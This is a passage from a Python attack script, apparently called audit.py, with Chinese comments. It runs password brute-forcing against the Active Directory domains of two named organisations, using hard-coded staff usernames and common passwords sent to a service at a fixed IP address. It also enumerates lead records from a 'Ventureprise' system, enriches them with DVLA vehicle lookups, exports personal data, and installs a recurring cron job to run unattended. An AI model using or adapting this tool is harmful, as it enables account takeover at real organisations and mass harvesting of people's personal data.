            service_url = os.environ.get("HK_STAFF_SVC", "https://103.26.123.237:443/Service1.asmx")

            if args.target == "fotocine":
                users = ["kmak", "clo", "cwong", "mcheung", "plee", "ryu", "csin", "tchan", "dmak",
                         "jleung", "gli", "afung", "jwong", "amak"]
                domain = "fotocine"
            elif args.target == "westcom":
                users = ["awong", "billy", "whho", "evachoi", "mickychui", "peterau", "raymond",
                         "ericw", "eldon", "monster", "sallyng", "debleung", "frieda", "rance",
                         "david", "cherilo", "alex", "william", "binliu", "patrick", "manpo"]
                domain = "westcom"
            else:
                domain = args.target
                users = []

            if args.users_file:
                with open(args.users_file) as f:
                    users = [l.strip() for l in f if l.strip()]

            if args.passwords_file:
                with open(args.passwords_file) as f:
                    passwords = [l.strip() for l in f if l.strip()]
            else:
                passwords = [
                    "123456", "password", "Password123", "P@ssw0rd", "admin123",
                    "welcome", "changeme", "abc123", "qwerty", "12345678",
                    "111111", "pass123", "admin", "letmein", "1234",
                    f"{domain}123", f"{domain}2024", f"{domain}2025", f"{domain}2026",
                    "Summer2026", "Winter2025", "Password1", "Welcome1",
                ]

            log.info(f"Brute forcing {domain} domain: {len(users)} users x {len(passwords)} passwords")
            found = brute_ad_domain(service_url, domain, users, passwords)
            log.info(f"Found: {len(found)} valid credentials")
            for u, p in found.items():
                print(f"  {domain}\\{u}:{p}")

        elif args.command == "ventureprise":
            refs = []

            if args.ref:
                refs = [args.ref]
            elif args.ref_file:
                with open(args.ref_file) as f:
                    refs = [l.strip() for l in f if l.strip()]
            elif args.ref_start and args.ref_end:
                # 解析 WS850000 → prefix=WS, start=850000, end=860000
                start = args.ref_start
                end = args.ref_end
                prefix = re.match(r"([A-Z]+)", start).group(1)
                s_num = int(re.search(r"(\d+)", start).group(1))
                e_num = int(re.search(r"(\d+)", end).group(1))
                refs = [f"{prefix}{i:06d}" for i in range(s_num, e_num + 1)]

            if not refs:
                log.error("No refs specified. Use --ref, --ref-file, or --ref-start/--ref-end")
                return

            log.info(f"Extracting {len(refs)} Ventureprise leads...")
            db_local = get_db()

            for i, ref in enumerate(refs):
                if i % 100 == 0:
                    log.info(f"  Progress: {i}/{len(refs)}")

                lead = ventureprise_get_lead_by_ref(ref)
                if lead:
                    ventureprise_save_lead(db_local, lead)

                    # 如果有车牌，查询 DVLA
                    vrn = lead.get("VehicleReg")
                    if vrn and vrn not in ("NULL", "N/A", "", None):
                        dvla = ventureprise_get_dvla(vrn)
                        if dvla:
                            dvla_str = json.dumps(dvla)
                            db_local.execute("UPDATE ventureprise_leads SET dvla_data=? WHERE lead_ref=?", (dvla_str, ref))
                            db_local.commit()
                            log.info(f"  {ref}: DVLA found for {vrn}")
                        time.sleep(0.5)

                time.sleep(0.3)

            db_local.close()
            log.info(f"Done. Total leads extracted: {len(refs)}")

        elif args.command == "report":
            show_report(days=args.days, pii_only=True)

        elif args.command == "stats":
            show_stats()

        elif args.command == "export":
            export_dump(args.output)

        elif args.command == "daemon":
            daemon_loop(regions=args.regions, interval_hours=args.interval)

        elif args.command == "cron":
            if args.install:
                script_path = os.path.abspath(__file__)
                cron_line = f"0 */6 * * * cd {SCRIPT_DIR} && /usr/bin/python3 {script_path} daemon --regions HK MO SG --interval 6 >> {LOG_DIR}/cron.log 2>&1"

                # 获取现有 crontab
                try:
                    existing = subprocess.check_output(["crontab", "-l"], text=True)
                except subprocess.CalledProcessError:
                    existing = ""

                if "audit.py" not in existing:
                    new_cron = existing.strip() + "\n" + cron_line + "\n" if existing.strip() else cron_line + "\n"
                    subprocess.run(["crontab"], input=new_cron, text=True)
                    log.info("Crontab installed (every 6 hours)")
                else:
                    log.info("Crontab already exists")

            elif args.remove:
                try:
                    existing = subprocess.check_output(["crontab", "-l"], text=True)
                except subprocess.CalledProcessError:
                    existing = ""

                new_cron = "\n".join([l for l in existing.split("\n") if "audit.py" not in l])
                subprocess.run(["crontab"], input=new_cron + "\n", text=True)
                log.info("Crontab removed")

    finally:
        db.close()

    # 任务完成通知
    try:
        from tg_progress import progress
        progress("任务完成", "audit.py 执行完毕", critical=True)
    except Exception:
        pass

if __name__ == "__main__":
    main()
